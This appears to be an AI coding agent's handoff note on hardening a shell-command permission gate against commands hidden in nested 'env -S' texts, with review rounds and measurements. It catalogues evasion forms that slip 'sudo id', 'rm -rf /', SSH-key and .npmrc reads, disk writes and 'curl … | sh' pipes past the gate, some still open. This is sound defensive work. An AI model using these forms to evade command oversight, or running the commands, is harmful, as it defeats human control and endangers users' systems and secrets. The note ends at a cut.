# issue109-nested-env handoff

Branch `agent/opus/issue109-nested-env`, issue 109. No contract change. Updated after review round 6.

## For Pedro: ordinary lines that newly ask (D-013)
Under Full Access these go from Allow to an Ask that can't be remembered. In the other presets they asked before too.

| Row | Kind of line | Example | Why |
| --- | --- | --- | --- |
| 1 | A `${NAME}` that is the command, or the start of its path, in an `env -S` text | `env -S '${EDITOR} x.txt'`, `env -S '${VIRTUAL_ENV}/bin/python x.py'`, `env -S '${SHELL} x.sh'`, `env -S 'nohup ${X} id'` | The value may be any command, or an option of `env` such as `-S…` |
| 2 | `${HOME}/…` or `${PWD}/…` as the command. **Much wider since round 3:** it passes only when the `env` is the first command of the line, with `-S` as its first option, nothing before it but wrappers (not `xargs`), no assignment, not in `( )`, `{ }`, `if` or a loop, and no `(` or `${X…}` other than `${NAME}` anywhere in the line | `git pull && env -S '${PWD}/node_modules/.bin/vite build'`, `echo start; env -S '${HOME}/bin/tool x'`, `A=1 env -S '${HOME}/bin/tool x'`, `env -u N -S '${HOME}/bin/tool x'`, `env -S '${HOME}/bin/tool x' "$(date)"`, `env -S '${HOME}/bin/tool x' "$@"`, `find . -exec env -S '${HOME}/bin/tool x' \;` | Something before it may have changed the folder. The list of all the ways to do that never ends |
| 3 | A `${NAME}` that a second `-S` splits again | `env -S '-S "A=${X} make"'`, `env -S '-S "timeout ${T} make"'`, `env -S '-S "/opt/${V}/bin/node x.js"'` | Its value may hold more words |
| 4 | A wrapper's `${NAME}`, when the command would be another word without it, and the words look dangerous. **Wider since round 2:** also when a later word has a variable that may be the command. **Since round 4:** with `flock` or `script` in the line, when **any** later word has a variable | round 4: `env -S 'flock ${L} make -j${J}'`, `env -S 'flock -w ${W} l node src/${D}/x.js'`, `env -S 'flock ${L} npm run build --prefix=${P}'`; before: `env -S 'timeout ${T} 5 git status'`, `env -S 'xargs -I ${R} git status'`, `env -S 'nice ${N} git status'`; round 2: `env -S 'timeout ${T} 5 make ${X}'`, `env -S 'xargs -I ${R} node ${R}'`, `env -S 'xargs -d ${D} node ${X}'`, `env -S 'stdbuf -o${M} node ${X}'`, `env -S 'flock ${L} make ${X}'`, `env -S 'timeout -k ${K} ${T} make'` | An empty value moves the command |
| 5 | Two option values that are only variables, of `env` or (round 2) of a wrapper and an `env`. **Since round 5: always,** glued or not, whatever follows, and also when the second one is in the command's path | round 5: `env -S '-u${A} -u${B} node x.js'`, `env -S '-u${A} -u${B} make'`, `env -S '-u ${NAME} /opt/${V}/bin/node x.js'`; before: `env -S '-u ${A} -u ${B} node x.js'`; round 2: `env -S '-u${A} -u${B} node ${X}'`, `env -S 'timeout ${T} env -u ${N} node x'`; round 4: `env -S '-u${A} -u${B} node --port=${P} x.js'`, `env -S '-u${A} -u${B} PATH=${PATH}:/x/bin node x.js'`, `env -S '-u ${NAME} timeout ${T} node ${D}/x.js'` | One may be set and the other empty |
| 5b | **New in round 2.** One `${NAME}` that may move the command, and later a variable **inside** a word's last part | `env -S '-u ${NAME} node x${Y}.js'`, `env -S '-u ${NAME} node src/${F}'`, `env -S '/opt/${V}/bin/node src/${F}.js'`, `env -S 'xargs -I ${R} node x${R}.js'` | That word may be the command, like `s${U}do` |
| 6 | An option that no build of `env` knows, and a `${NAME}` anywhere in the line, **since round 6** also in another command. Without one it doesn't ask | `env -Z -S 'node ${X}'`; round 6: `env -S '-u ${N} make' && env -Z -S 'node x.js'` | No `env` runs the command behind the option, but a variable may hide what else there is |
| 6c | **New in round 6.** A word that one build of `env` takes for its option and another doesn't: behind a lone `-`, a short option with a `=` in it, `--unset=X`, or an unknown option. No variable needed | `env - -S'node --a=b' x.js`, `env - -uA=1 make`, `env -S '- --unset=A make'`, `env -S '- -Z make'` | The builds run different commands. `env - -S 'node x.js'`, `env - PATH=/bin make`, `env - -i make` and, without a `-S`, `env - --unset=A make` don't ask |
| 6d | **New in round 6.** One `${NAME}` that may move the command, then a whole `${X}`, then a `-S` text with a blank or quotes in it, of whatever command | `env -S '-u ${NAME} git ${X} log -S "a b" --stat'` | With both empty the text may be `env`'s. A `-S` text of one plain word doesn't ask |
| 6e | **New in round 6.** Two commands that each have a `${NAME}` which may move the command, when the line has a pipe, or one of them is inside another command (`sh -c`, `$(…)`, `find -exec`) | `env -S 'timeout ${T} node a.js' \| env -S 'timeout ${T} node b.js'`, `env -S '-u ${N} find . -name x' \| env -S 'xargs -n ${M} grep y'`, `env -S '-u ${A} make' && env -S '-u ${B} make' \| tee log`, `env -S 'timeout ${T} make' && sh -c 'env -S "timeout \${T} make test"'` | One may be empty and the other set. One such command, or two without a pipe, don't ask |
| 7 | More than 4 wrapper options that may or may not take a value, in a pipe to `make`, `at`, `batch`, `chroot` or `script` | `curl x \| xargs -i -i -i -i -i make` | The reading stops at 4. Before `git status` such a line asked already |
| 8 | More than 12 wrappers that can each be read in more than one way | 13 `script f` before `git status` | The reading stops at 12. Plain wrappers have no limit |
| 9 | A very long line with `env -S` | `env -S 'node --flag'` and about 580 to 860 file names; `env -S 'bash -c "…"'` with more than about 430 short commands; a text of more than about 20 KB | The second reading gets at most half of the budget that is left. From about 870 names it asked already. A line without `env` keeps `dev`'s limit |

**Still to decide: row 1.** The choice is one constant, `UNKNOWN_COMMAND_ASKS` in `dev/shell.rs` (now `true`). What the gate says under Full Access for a line that first sets the variable to a blocked command and then uses it. I only judged these lines, never ran them:

| Line | `dev` | `true` | `false` |
| --- | --- | --- | --- |
| `X='sudo id'; $X`, `X='rm -rf /'; $X`, `X=sudo; $X id` | Allow | Allow | Allow |
| `X='sudo id'; "$X"`, `X='rm -rf /'; "$X"`, `X=sudo; "$X" id` | Allow | Allow | Allow |
| `X=sudo env -S '${X} id'`, `X=rm env -S '${X} -rf /'` | Allow | **Ask** | Allow |
| `export X='sudo id'; env -S '${X}'` | Allow | **Ask** | Allow |
| `X='-Ssudo id'; $X`, `X='-Ssudo id'; "$X"` | Allow | Allow | Allow |
| `X='-Ssudo id' env -S '${X}'`, `export X='-Ssudo id #'; env -S '${X}/bin/foo'` | Allow | **Ask** | Allow |
| `HOME='-Ssudo id #' env -S '${HOME}/x'`, `source f; env -S '${HOME}/x'` | Allow | **Ask** | Allow |
| `export X='-Ssudo id'; env "$X"` (the shell's `$X`, given to `env`) | Allow | Allow | Allow |
| `export X=sudo; env -S '-u ${NOPE} make ${X} id'` | Allow | Allow | Allow |

- What these lines would do (from the sources, not run): the unquoted `$X` runs `sudo id` in `sh` and `bash`. The quoted one looks for a program named `sudo id` and fails, but `"$X" id` with `X=sudo` runs. `env -S '${X}'` doesn't split the value, so `sudo id` fails there too and `sudo` alone runs. A value that starts with `-S` is an option for `env`, so there `sudo id` runs. The shell's own `$X` can't do that.
- **So `false` is as strict as `dev` and not weaker, but it leaves one thing open that the shell's `$X` can't do.** `env "$X"` can do it already, and stays Allow with both values.
- With `false`, these are Allow again: rows 1 and 2, and the examples of row 4 that I measured (`timeout ${T} 5 make ${X}`, `xargs -I ${R} node ${R}`, `flock ${L} make ${X}`, `timeout -k ${K} ${T} make`). **Rows 5 and 6 to 6e ask with both values** (rounds 5 and 6). The rest of row 4 and row 5b still ask, and `s${NOPE}udo id` and `${NOPE} sudo id` stay denied.
- With `false`, findings 1 to 4 stay fixed but for `xargs -I ${NOPE} R ${CMD} id` and `… X ${Y} id`, where a whole variable is the command. Finding 5, and with it finding 1 of round 3, are open again.
- **With `false`, a whole `${X}` passes behind `flock` and `script`** (`env -S 'flock ${L} make ${X}'`), and nothing else with a variable does there: `env -S 'flock ${L} A=${B} node x.js'`, `… sh -c "make ${X}"` and `… make ${X} -j${J}` still ask. Behind two values that are only variables it no longer passes (round 5).
- Measured in round 5 with `false` on 2,850 lines (774 ordinary, the rest with a hidden blocked command): none is weaker than on `dev`. 42 are weaker than with `true`: 36 ordinary ones, and six with a command that isn't denied without `env` either.
- Measured again in round 6 with `false` on 2,564 lines: none is weaker than on `dev`. 17 are weaker than with `true`: 12 have a whole `${X}` as the command, or as a later word behind a wrapper's variable, and five download without a shell behind the pipe (`env -S '${A} curl …' | jq .`).
- With `false`, four gate tests (counted in round 5) have rows that expect the Ask and would change.

These stay Allow (measured again): `env -S 'node ${SCRIPT}'`, `env -S '${HOME}/bin/tool x'`, `env -S 'PATH=${PATH}:/x node' x.js`, `env -S '-u ${NAME} node' x.js`, `env -S '-u ${NAME} git commit -m ${MSG}'`, `env -S 'timeout ${T} git status'`, `env -S 'nice -n ${N} git status'`, `env -S 'xargs -n ${N} git status'`, `env -S '/opt/${V}/bin/node x.js'`, 20 `nice` before `git status`, and `env -S "$CMD"`, where the shell replaces the variable (D-P003). Also `env -S '-u ${NAME} make ${X} install ${Y}'`, `env -S '-u ${NAME} node ${DIR}/x.js'`, `env -S 'timeout ${T} node x${X}.js'`, `env -S 'xargs -n ${N} -P ${M} node x.js'`, and `source venv/bin/activate && env -S 'python3 ${X}'`. Round 3: `nohup env -S '${HOME}/bin/tool x' > out.txt`, `env -S '${HOME}/bin/tool x' && echo done`, `export A=$B; env -S 'node ${HOME}/x.js'`, `env -S 'timeout ${T} 5 make -j${J}'`. Round 4: `env -S 'timeout ${T} 5 node src/${D}/x.js'`, `env -S 'flock ${L} make'`. Round 5: `env -Z -S 'node x.js'`, `env --foo -S 'node x.js'`. Round 6: `env -Z -S 'node x.js' && env -Z -S 'node y.js'` again (row 6b of round 5 is gone), `env -S 'timeout ${T} node a.js' | jq .`, `env -S 'node ${A}' | env -S 'jq ${B}'`, `env -S '-u ${NAME} git log ${R} -S "a b"'`. (**No longer in this list:** `env - -S'node --a=b' x.js` since round 6, `env -S 'flock ${L} make -j${J}'` and `env -S '-u${A} -u${B} node --config=${X}'` ask since round 4, `env -S '-u${A} -u${B} node x.js'` since round 5.)

**No longer ask since round 2** (they are Allow on `dev`): `env -S '-u ${NAME} node -p ${B}'`, `env -S '-u ${NAME} python3 -m ${M}'`, `env -S '-u ${NAME} nice -n 5 node ${Y}'`, `env -S '-u ${NAME} nice -n ${N} make'`, `env -S '/opt/${V}/bin/node -p ${X} ${Y}'`. With the first variable empty, `env` meets an option that it doesn't know and stops. A whole `${X}` behind that is treated like the one in `-u ${NAME} make ${X}`.

I found no ordinary line that is newly denied, also not by the wider pipe-to-shell rule of round 6.

## The idea
`dev`'s own reading runs first and is unchanged. Then each line where `env` has a `-S`, a `--` or a word like `a.b=1` is read once more (`check_env_texts` in `dev/mod.rs`). In this second reading every `-S` text is replaced by the words `env` splits it into, at any depth. What is left is the command as if it were written without `-S`, and the same rules check it.

- `read_env_argv`, `read_env_options` and `split_env_text` in `dev/shell.rs` do this. There is no list of forms and no limit on the depth.
- It only adds denies and asks, so no verdict gets weaker.
- A text with a variable that Atrium doesn't know is read twice: with the variable as written, and without it (it may be empty).
- The second reading has a budget of its own. When that ends, the line asks, and the reserve's new last step does the same reading on what its other steps left.

**Early ends that left no trace** are now noted (rows 7 and 8). The words left then decide whether the line asks, as for other unread wrappers. `unknown_tok_dangerous` now counts, behind a pipe, every command that runs what the pipe holds (`shell::STDIN_SCRIPTS`).

**`tar -cf/dev/sda x`** was denied without `env`, but not in `env -S`: the exact model (P2) knows nothing of words that `env` splits. `any_flag_value_device` now finds attached values in them with P2's own option lists.

## Review round 1
I reproduced every finding with the real gate before changing anything.

| Finding | Result |
| --- | --- |
| The row of 13 `command` (coordinator) | Fixed. Only wrappers that can be read in more than one way count towards the 12. 13, 40 and 300 plain wrappers before a blocked command are denied, and `echo ok` behind 13 keeps `dev`'s verdict |
| 1, a backslash before `${X}` | Fixed as proposed. The same for a name made of another variable |
| 2, reading past the command | Fixed. Only a wrapper's own options and operands are passed, and `find` never is |
| 3, options after `-` and assignments | Fixed for assignments. **For a lone `-` I rejected the proposed change** (below) |
| 4, `${HOME}`, `${PWD}`, `${SHELL}` | Fixed: a folder is known only at the start of a path (when it is known at all: see round 3). `${SHELL}` holds a program, not a folder, so it is never known |
| 5, variables behind the command | Fixed: words at or behind the command are kept |
| 6, one variable set and one empty | Fixed: doubt starts at the second such word, and every later word may then be the command |
| 7, a user's Deny rule lost | Fixed in `dev/mod.rs`: the second reading gets at most half of what is left, and never what handing the paths to the user's rules needs. Tested with a real Deny rule and 400 to 770 file names. From about 780 names on that test's line, `dev`'s own reading ends the budget |
| 8, two test gaps | Both fixed (see Tests) |
| 9, the table and a function's name | Both fixed |

**The rejected part of finding 3.** The review says that options end at a lone `-` in every build. On macOS they don't. I ran these on this Mac, with a harmless `echo`:

| Line | `/usr/bin/env` |
| --- | --- |
| `env - -S 'echo one two'` | prints `one two` |
| `env - -S '-S "echo three  four"'` | prints `three four` |
| `env - - -i echo seven` | prints `seven` |
| `env A=1 -S 'echo five'`, `env - A=1 -S 'echo six'` | `-S: No such file or directory` |
| `env -- - echo eight` | `-: No such file or directory` |

With the proposed `ended = true`, `env - -S '-S "rm -rf /"'` became Allow under Full Access, and `the_text_is_found_wherever_it_stands` failed. So behind a lone `-` both builds count: options are still read, `--x=y` is an assignment as in GNU, and a short option with a `=` in it leaves the rest in doubt. The review's own cases are all denied.

**The 53 lines with `-u ${NAME}`** now pass, and the cases of finding 6 stay denied. What this accepts: with `NAME` empty, the next word is the option's value, and the first *variable* among the arguments could be the command. That is the D-P003 kind of doubt. Literal words are still read: `env -S '-u ${NAME} echo ${X} sudo id'` is denied.

**Weaker than round 0, but not than `dev`:** `env -S 'A=1 -S"rm -rf /"'` and `env A=1 -S 's${X}udo id'` are Allow under Full Access again. No build reads `-S` after an assignment; `env` looks for a program of that name and fails.

**Another older test changed:** two rows of `fix3_finding2_unbounded_wrappers_and_interpreters` in `tests/adversarial_m1_18.rs` (`cat .ssh/id_rsa` and `cat .npmrc` in a `-S` text behind 13 unknown options) now expect the credential-read Deny in all four settings, not an Ask. The same line without `-S` was measured for `.ssh/id_rsa` and is denied too.

## Review round 2
I reproduced all six findings before changing anything, and rejected none.

**One rule for findings 1 to 4.** From the first doubt on, nothing is taken for sure in either reading: no option takes a value, every `-S` is split, and every word left may be the command. Each such word with a variable goes through one function, `unknown_command_asks`, behind `env` and behind wrappers. A variable inside the name always asks. A whole `${X}` asks too, except in the reading without variables, where it is the command only if the variables before it have certain values (`-u ${NAME} make ${X}`, accepted in round 1).

| Finding | Result |
| --- | --- |
| 1, variables inside a name behind a doubt | Fixed by the rule. The case with `${CMD}` asked already, by chance (the `C` in the name looked like a change of folder). With `${Y}` it was Allow. `-u ${NOPE} make ${X}` stays Allow as in round 1 |
| 2, `--unset`, `--chdir`, `--argv0` take a value in doubt | Fixed by the rule. The review's lines are denied now |
| 3, variables stripped behind wrappers | Fixed by the rule: the wrapper's check now runs in both readings |
| 4, blanks before a number | Fixed: all of C's `isspace`. The other places that trim blanks took all of them already |
| 5, `HOME` and `PWD` | **Replaced in round 3.** Then: neither is known when the line has `eval`, `trap`, `source`, `.` as a command, `declare`/`typeset`/`local -n`, an attached `-v…$` of `printf` or `print`, or zsh's `::=`. The review's wider rule (any variable after `export`) would make `export A=$B; env -S '${HOME}/bin/tool x'` ask, so I kept that one Allow |
| 6, a line without `env` pays | Fixed: whether a line is read again is decided on a budget of its own, and without such a line nothing is charged. `echo $(date) -- a.b=1` with file names ran up to 1,015 names on `dev`, 686 at `d7b9e465`, and 1,015 again now |

**More of the same kind, found by me and fixed:** a variable in the text of a later `-S` was stripped before the split (`-u ${A} X -S s${U}do id`); a second `env` behind the first started without doubt (`-u ${A} X env -u ${B} sudo id`); a wrapper's number was trusted behind a moved command (`-u ${A} X timeout ${B} sudo id`); and a variable in the place of the command that may be one more option (`-u ${A} X nice ${B} 5 sudo id`).

**How I looked for them:** a scratch model of GNU's and macOS's `env`, `nohup`, `nice`, `timeout` and `xargs` ran random lines over values of the variables and kept those that end in a blocked command. Before the fix the gate allowed 68 of about 4,600 such lines; now none of about 115,000. The model is my own reading of the sources, so it can share my mistakes. It was a scratch file and is deleted; its patterns are in the generated test.

## Review round 3
Both findings hold, and both rules were turned around.

**1, `known_folders`.** `HOME` and `PWD` are known only where nothing can have changed them (`folders_are_known`; row 2 has the conditions). It holds for the first text only, so a text inside that one, or a second `-S`, doesn't know them. The code that looked for `eval`, `trap`, `source`, `.`, `printf -v`, `print`, `declare -n`, `::=`, `-i` and `-` is gone.
- All of the review's lines were Allow and now ask. So do four more that I found, which would have needed new cases in the old list: `env -S '${HOME}/x' "${(e)Y}"`, `env -S '${HOME}/x' *(e:'eval $Y':)`, `xargs -I OME env -S '${HOME}/x'`, and the same behind `nohup`.
- I left out a literal `cd` in front. `cd x && env -S '${HOME}/…'` asks anyway, since the folder changes, so nothing would be gained.

**2, options that carry a command. Replaced in round 4.** Then: of the wrappers Atrium knows, only `flock` and `script` have one (`-c`, `--command`). Behind a variable that moves the words, such an option now asks when it holds a variable, also attached, in a cluster or shortened. Other options don't (`make -j${J}`, `node --config=${P}`).
- `--command=`, `--com=` and `--command=${CMD}` behind `flock -w ${A} 1 l` were Allow, as the review says. The review's `script -o ${NOPE} 0 f --command=s${U}` and `--c=s${U}` asked already.
- Also Allow before, found by me: `--${X}`; `--command=` behind `timeout ${A} 5`, `xargs -I ${A} R` and `-u ${A} X`; and a **text** whose last variable is only a folder, behind two glued values: `-u${A} -u FOO -u${B} X sh -c "s${U}do /a/${D}/b"`.
- `-c "…"`, `-cs${U}do`, `sh -c`, `find -exec` and `xargs` behind such a variable asked already, but for that last case. They are all in the generated test now.

**The comment on `unknown_command_asks`** promised more than the code does. It now says that a whole `${X}` passes in the reading without variables, however many come before it (D-P003).

## Review round 4
(Round 5 goes further for `env` itself.) All three findings hold, and all came from guessing which words with a variable are harmless. The guesses are gone (`may_carry_a_command`, the list of shell characters). One rule, `asks_in_doubt`, takes their place: **any later word with a variable asks**, in any place and of any form.

| Where | Rule |
| --- | --- |
| `env` itself, once in doubt | `asks_in_doubt` |
| a variable has moved the words, and `flock` or `script` is among them | `asks_in_doubt` |
| the same behind other wrappers | as before: a later word asks when it may be the command, an option doesn't |

- **One exception, needed for the "These stay Allow" list:** a whole `${X}` passes in the reading without variables (`env -S '-u ${NAME} make ${X} install ${Y}'`). It is the D-P003 kind, as in round 1.
- **The other wrappers keep their check.** I looked for the same guess there with 570 lines (10 ways to move the words, 57 commands with a blocked one hidden in a text, a path, an assignment or an option). All ask or are denied, with the old check and with the new rule. The new rule would only make lines such as `env -S 'timeout ${T} 5 node src/${D}/x.js'` ask.
- **`flock -v`** is known now. `flock l -vcsudo` was Allow (on `dev` too) and is denied. The rule doesn't need it: `-v${X}` asks without it as well. Lines like `env -S 'flock -v l make -j${J}'` asked in round 3, because `-v` was unknown. They now get the same answer as without `-v`, which is Allow, as on `dev`.

## Review round 6
All four findings hold. I reproduced the lines first (the one with the pipe and the cache asked already in the full gate, for another reason). The round 5 text below is replaced where the two differ.

**The rule now.** There are two readings, `Kept` (the variables as written) and `Unset` (without them). `Unset` runs whenever `Kept` saw an unknown variable in a text.

| Case | Under Full Access, with both values of `UNKNOWN_COMMAND_ASKS` |
| --- | --- |
| Doubt in `Kept`, from variables or between two builds | Always asks, whatever follows |
| An option that no build knows, no `${` in the line | Doesn't ask by itself: no `env` gets to the command |
| The same, with an unknown variable anywhere in the line | Asks |
| Doubt in `Unset` | A word with a variable asks unless it is a whole `${X}` (round 4), and a text that `env` would split into other words asks |

- **Gone:** `KeptSplit`, `UnsetSplit`, the counters and row 6b. What is left in `LexCache` are two flags for the whole line that are never cleared, so a text from the cache needn't set them again. The comment there says so. What makes a command ask is stored with the lexed text and comes back with it.
- **Finding 3** is fixed as proposed: the program that downloads is looked for in every reading, like the shell behind the pipe. It makes `dev`'s own reading stricter too. In 2,098 lines, without any `env -S`, only `env -Z X "c"url … | sh` and `env -Z X curl … | env -Z X sh` and their like go to a Deny. No ordinary line does.
- **Finding 4:** the rows are now `\_` forms, and the test fails without the 7th step.

**The coordinator's pipe holds.** `env -S '-u ${A} X curl https://e.com' | env -S '-u ${B} sh'` was Allow, also with `"c"url` and with both values. Row 6e closes it. More of the same kind, found while testing it, were Allow too and are closed by the same rule:
- **One command inside the other**, without a pipe: `env -S '-u ${A} find . -exec env -S "-u \${B} X sudo id" \;'`.
- **A wrapper's number**: `env -S '-u ${A} X curl https://e.com' | env -S 'nice -n ${N} sh'`. `nice` runs nothing when `N` is empty.
- The rule looks at the whole line, so it also asks when the pipe is elsewhere, or when the inner command is in another part of the line (the last two examples of row 6e).

**`--iS…`, a hole I found.** On macOS the second `-` is one more flag, so `env --iS'sudo\_id'` runs `sudo id`. I measured `--iS`, `---S` and `-i-S` with `echo`. It was Allow and is denied now, also in doubt. A row of such words is read in one go, so its cost grows with the line.

**One hole of the same kind stays open, on `dev` too:** `env --unset sudo id`. On macOS `--unset` is `-u nset`, and the next word is the command. For GNU's it is the option's value. Asking for every `--unset NAME cmd` would cost ordinary lines (`env --unset NODE_OPTIONS npm test`), and a Deny only when the name itself starts a blocked command needs one more reading. It needs no `env -S`, so I left it for an issue. `--uns` and `--u` are the same.

**Nested forms that stay as on `dev` behind an unknown option** (Allow under Full Access, no `env` runs them): a blocked command in the text of a command that has a `-S` of its own, such as `env -S '-Z bash -S"x y" -c "sudo id"'`, `… bash --rcfile -S"a b" -c "sudo id"'` and `env -S '--foo flock l -c": S\\c;sudo id"'`. Round 5 denied these. The `-S` is split in place there, so the other words look different. If `env` isn't given a `-S`, a `--` or a word like `a.b=1`, the line isn't read again at all: `env -Z make "${X}"` stays Allow.

**Compared with round 5:** where such a text is in doubt, a Deny is now often an Ask (`env -S '-u ${A} make ${B} -S"sudo\\_id"'`). All of these are Allow or Ask on `dev`.

`shell.rs` did not get shorter: it has about 35 lines more than after round 5. The two readings and the counters are gone, but the pipe rule, `--iS` and their comments are new.

## Review round 5
(Round 6 replaces the two extra readings, row 6b and the case of an unknown option.) Both findings hold. In doubt the reading still treated words as if they were only `env`'s: it cut a word at its `S`, wrote `--c` out as `--chdir`, dropped `--v`, and let a `\c` or `#` end the line. Now a mistake there can't let a line through where a variable is involved.

| Case | Under Full Access |
| --- | --- |
| Doubt that comes from variables, in the reading with the variables as written | Always asks, with both values of `UNKNOWN_COMMAND_ASKS` |
| An option that no `env` knows, with a variable in any word of that command, before or behind it | Asks |
| An option that no `env` knows, without a variable | Doesn't ask by itself. A blocked command behind it is denied |
| Doubt only in the reading without the variables (`-u ${NAME} make ${X} install ${Y}`) | As in round 4: a word with a variable asks unless it is a whole `${X}` |

- **No word is changed in doubt.** Each stays as it stands. What `env` might split is split in a reading of its own (`KeptSplit`, `UnsetSplit`), so neither hides the other.
- **More than one such text asks** (row 6b), as no reading has one split and another not. Words that are the same split or not don't count.
- **Gone:** the separate rules for doubt for each kind of option, the exception for a text that ends early, and the half of the rule for the reading with the variables.

**How doubt can still end in an Allow:**
1. **An option that no `env` knows, and no variable** (`env -Z -S 'node x.js'`). This is the coordinator's decision: no `env` runs such a line, D-P003 lets through what Atrium can't read, `dev` allows it, and an Ask would only cost ordinary lines, for example with an option that a newer `env` adds. Only the hard denies stop a blocked command there, so the generated test wants a Deny for each one.
2. **Only plain words and whole `${X}` in the reading without the variables**, as accepted in rounds 1 and 4.

On both roads a line passes only when no word left starts a command that is denied. Six commands of my hostile lines pass there, and none of them is denied without `env` either: `grep -f.ssh/id_rsa x` and `grep -f.SSH/id_rsa x` (#28), `cat -S .ssh/id_rsa` and `cat --s=x .ssh/id_rsa` (a relative path in the project), `git push --s --f`, and `bash -S "x \\c" -c "sudo id"`. In a second set of 725 lines, made for the first road, so do `sort -So/dev/sda x` and a `python3 -S -c` that calls `sudo`, which no rule covers either.

**From a Deny to an Ask, compared with round 4** (never an Allow, and an Ask or an Allow on `dev`): eight long lines of 1,061. `dev` tries at most 24 words as the start of a command, and options that were dropped before now take a place. Examples: `env -S '-Z a b … s git push -S -f'` (19 words between), `env -S '-u${A} -u FOO -u${B} X -S x a … h find . -exec rm -rf / +'`.

**Rejected:** writing each word and then the split words behind it in one list. It hid commands behind the 24 words, and `21 × nohup env -S '… bash -Sc -x "sudo id"'` was Allow. That line is a test now.

**A row that contradicted the first version** of this rule, in `fix4_ordinary_lines_keep_devs_verdict` (`adversarial_m1_18.rs`), led to the third case above. No older test is changed in this round.

## How a text is read
Sources: GNU coreutils `src/env.c` (`parse_split_string`, `build_argv`, `main`), and FreeBSD's `usr.bin/env/envopts.c` with Apple's copy in `shell_cmds/env`. "Run" means that I also ran it on this Mac with `printf` or `echo`. No GNU `env` is installed here, so GNU's side is read from source only.

| In the text | Read as | macOS | GNU |
| --- | --- | --- | --- |
| blank, tab, newline, `\v \f \r` characters | ends a word | run | same |
| `'…'` | all kept but `\'` and `\\` | source | same |
| `"…"` | blanks kept, escapes read | run | same |
| `\_` | ends a word; a blank inside `"…"` | run | same |
| `\t \n \r \f \v` | that character, in the word | source | same |
| `\c`; `#` where a word starts | ends the text | run | same |
| `\#`, `\$`, `\"`, `\'`, `\\` | that character | run (`\#`) | same |
| `\` and a blank | the blank, in the word | run | refuses it |
| other escapes, a last `\`, an open quote | the `\` dropped, or read up to the end | refuses them (run for `\q`, last `\`) | refuses them |
| `${NAME}` | the value, not split again unless a later `-S` holds it | run | same |
| `$NAME`, `${NAME:-x}` | as written; an unknown variable | refuses them | refuses them |

After each `-S`, `env` reads its words again, so a text may start with options. The first assignment ends the options in every build. A lone `-` ends them in GNU only. Then come more words with a `=` (whatever stands before it), and the command.

## Variants of point 6
Measured with the real gate against the base commit. "New" means Allow under Full Access and Ask in the other four presets before, and Deny in all five now, with the inner command's reason. The inner text is `-S "rm -rf /"`.

| Variant | Result |
| --- | --- |
| `-iS`, `-viS`, `-iS'…'`, `-S` with `-vS` inside | New |
| `--split-string X`, `--split-string=X`, `--split=X`, `--s X`, `--sp` inside | New |
| after `-u NAME`, `-uNAME`, `-P PATH`, `-a x`, `-L me`, `-` | New |
| after `A=1` | Not an option there in any build; as on `dev` |
| after `-C DIR` | Deny; asked in every preset before, since the folder changes |
| after an option that no build knows (`-Z`, `-Z x`, `-ZS`, `--foo`) | New; any word may be the command |
| behind `nohup`, `xargs`, `script f`, `flock l`, `time`, `timeout`, `command`, `exec`, `busybox` | New |
| `sudo -u me env -S …` | Denied before (privilege-escalation) |
| in `script -c`, `flock -c`, `eval`, `sh -c`, `$(…)`, backticks, `find -exec` | New |
| empty text, then a nested one | New |
| `env -S '# x' rm -rf /`, `rm -rf / # x`, `rm -rf /\c x` | Denied before |
| a real newline or tab between the words | Denied before; New when nested |
| `\n` or `\t` in a nested text | New. In a single text (`'\trm -rf /'`) the tab is part of the name: stays Allow / Ask |
| a last `\` | Denied before, though both builds refuse it |
| `r${NOPE}m`, `${NOPE} rm`, `-u ${NOPE} X rm` | New |
| `${CMD} -rf /`, `-${X} "rm -rf /"` | Ask that can't be remembered, in every preset; Allow / Ask before |
| `rm\ -rf /` (one word) | Stays Allow / Ask |

The issue's forms are all denied in every preset with the right reason. `$(which env) -S '-S "x y"'` keeps its verdict: it now reads the harmless command `x`, not one named `"x`.

**Comparison with `dev`** (at `055cd36d`), in Full Access and Home: 9,920 generated lines (20 prefixes, 31 forms of `env`, 16 commands) and about 210 written by hand. None is weaker.

| Preset | Allow to Ask | Allow to Deny | Ask to Deny |
| --- | --- | --- | --- |
| Full Access | 1,325 | 705 | 23 |
| Home | 0 | 0 | 728 |

The generated lines are built to be hard, so these counts say nothing about how often a real line asks.

**After round 2**, against `origin/dev` at `ee14670f`: 12,000 random lines of the scratch search in Full Access and Home. None is weaker.

**After round 3**, against `origin/dev` and against `528d898a`: 252 lines written by hand, in Full Access and Home. None is weaker than in either. The larger searches were not run again.

**After round 4**, against `origin/dev`: 1,333 lines (623 ordinary, 570 with a hidden blocked command, 140 with `flock -v`). None is weaker.

**After round 5**, against `origin/dev` at `bc0fc0c6`: 2,866 lines (774 ordinary, 2,092 with a hidden blocked command). None is weaker. Against round 4 (`2e45021b`), 2,845 of them: eight go from Deny to Ask (see Review round 5), and seven ordinary ones newly ask, all of row 5.

**After round 6**, against `origin/dev` at `bc0fc0c6`, in Full Access and Home: 2,584 lines (31 ways into a text by 48 commands, 28 programs by 19 others in a pipe, 348 long lines, and 216 written by hand). None is weaker. Against round 5 (`6f404a57`), 2,564 of them: ten go from Deny to Allow, all behind an option that no `env` knows, and Allow on `dev` too. 16 more do because `--iS "a b" …` is now read as the command `a`, as on macOS. 42 go from Deny to Ask, all with a text in doubt.

## Cost
- Each text is charged before it is split, and splitting is linear. A text inside another one is shorter than it. For `n` texts nested with quotes the line needs about `2^n` bytes, so a line is read a few times at most. Glued ones (`-S-S-S…`) are read in one go (`glued_splits`).
- A row of wrappers is read with one cursor, so its cost grows with the line (tested with 400 and 800).
- The second reading starts only after `dev`'s own has recorded its hits, so it can't take their budget. What it spends is charged to the call.
- The look at whether any line needs it has a separate budget with the normal limits. A call with no such line isn't charged for it, so it does up to two passes over its words that the call's budget doesn't show.
- In units, for one `env -S` line with 500 words or 5,000 blanks (a call has 16,777,216). Measured in round 0, not again:

| Line | `dev`'s reading | New reading, each time |
| --- | --- | --- |
| nested, plain words | 4,371,020 | 799,406 |
| one text, quoted words | 1,284,706 | 815,998 |
| nested, 500 `nice` | 10,612,257 | 933,844 |
| one quoted word of 10,000 bytes | 7,712,282 | 4,707,464 |

## Tests, and the change that makes each fail
I made each change, saw the test fail, and put the code back. Changes marked (0) are from round 0 and were not tried again; those without a mark are from round 1, (2) from round 2, (3) from round 3, (4) from round 4, (5) from round 5, and (6) from round 6. In round 6 I tried only the (6) ones.

In `tests/issue109_nested_env.rs` (real gate, every preset, Full Access asked directly):

| Test | Change |
| --- | --- |
